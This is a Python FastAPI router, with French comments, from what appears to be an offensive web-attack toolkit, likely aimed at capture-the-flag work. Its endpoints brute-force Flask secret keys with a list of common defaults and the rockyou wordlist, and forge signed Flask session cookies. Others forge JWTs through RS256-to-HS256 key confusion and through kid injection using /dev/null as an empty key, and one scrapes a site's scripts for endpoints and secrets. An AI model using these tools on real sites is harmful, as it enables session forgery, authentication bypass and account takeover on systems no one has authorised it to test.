"""Endpoints web supplémentaires (cookies de session Flask...).

Fichier séparé du gros routeur web_attack pour limiter les conflits en
travail parallèle. Même préfixe `/api/web`, enregistré à côté dans main.py.
"""
from __future__ import annotations

import json

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel

from .. import web_recon, web_tokens
from ..config import find_rockyou

router = APIRouter(prefix="/api/web", tags=["web"])

# Clés secrètes Flask qui traînent partout (tutoriels, exemples, défauts) --
# testées en premier, avant la grosse wordlist.
_COMMON_FLASK_KEYS = [
    "secret", "secret_key", "SECRET_KEY", "change-me", "changeme", "CHANGEME",
    "your-secret-key", "your_secret_key", "my-secret-key", "dev", "development",
    "flask", "password", "123456", "admin", "test", "supersecret", "super-secret",
    "key", "s3cr3t", "secretkey", "please-change-me", "CHANGE_ME", "not-so-secret",
    "this-is-secret", "default", "insecure", "qwerty", "letmein", "ctf", "flag",
]


class CookieBody(BaseModel):
    cookie: str


@router.post("/flask/decode")
def flask_decode(body: CookieBody):
    """Lit le contenu d'un cookie de session Flask (il n'est pas chiffré)."""
    try:
        return web_tokens.decode_payload(body.cookie)
    except Exception as e:  # noqa: BLE001
        raise HTTPException(400, f"décodage impossible : {e}")


class FlaskCrackBody(BaseModel):
    cookie: str
    wordlist: str | None = None   # chemin absolu, sinon rockyou si trouvé
    max_words: int = 2_000_000


@router.post("/flask/crack")
def flask_crack(body: FlaskCrackBody):
    """Retrouve la clé secrète : clés Flask courantes d'abord, puis la
    wordlist fournie (ou rockyou si disponible)."""
    words = list(_COMMON_FLASK_KEYS)
    wl = body.wordlist or find_rockyou()
    if wl:
        try:
            with open(wl, encoding="utf-8", errors="ignore") as f:
                for i, line in enumerate(f):
                    if i >= body.max_words:
                        break
                    w = line.rstrip("\r\n")
                    if w:
                        words.append(w)
        except OSError as e:
            raise HTTPException(400, f"wordlist illisible : {e}")
    r = web_tokens.crack(body.cookie, words)
    r["wordlist_utilisée"] = wl or "(clés courantes seulement -- aucune rockyou trouvée)"
    return r


class FlaskForgeBody(BaseModel):
    payload: str   # JSON (objet) du contenu de session voulu
    secret: str


@router.post("/flask/forge")
def flask_forge(body: FlaskForgeBody):
    """Fabrique un cookie de session Flask signé avec la clé donnée."""
    try:
        payload = json.loads(body.payload)
    except json.JSONDecodeError as e:
        raise HTTPException(400, f"payload JSON invalide : {e}")
    cookie = web_tokens.sign(payload, body.secret)
    return {"cookie": cookie,
            "verdict": "Mets cette valeur dans le cookie « session » de ton navigateur (ou -b "
                       "\"session=...\" avec curl)."}


class JwtConfusionBody(BaseModel):
    payload: dict
    public_key: str


@router.post("/jwt/confusion-rs-hs")
def jwt_confusion(body: JwtConfusionBody):
    """RS256 -> HS256 : signe un JWT en HS256 avec la clé publique RSA."""
    return web_tokens.jwt_confusion_rs_to_hs(body.payload, body.public_key)


class JwtForgeHs256Body(BaseModel):
    payload: dict
    secret: str = ""
    kid: str | None = None


@router.post("/jwt/forge-hs256")
def jwt_forge_hs256(body: JwtForgeHs256Body):
    """Signe un JWT en HS256 avec une clé choisie + un kid injecté
    (ex: kid pointant vers un fichier au contenu connu, ou /dev/null -> clé
    vide)."""
    extra = {"kid": body.kid} if body.kid else None
    token = web_tokens.jwt_sign_hs256(body.payload, body.secret.encode(), extra)
    return {"token": token,
            "verdict": "Si le serveur résout le kid vers une valeur que tu connais (fichier au "
                       "contenu prévisible, /dev/null = clé vide, ou injection renvoyant une valeur "
                       "choisie), signe avec cette valeur et il acceptera le token."}


class JsReconBody(BaseModel):
    url: str
    via_caido: bool = False


@router.post("/js-recon")
async def js_recon(body: JsReconBody):
    """Récupère la page et ses scripts, en extrait endpoints et secrets."""
    return await web_recon.recon(body.url, body.via_caido)
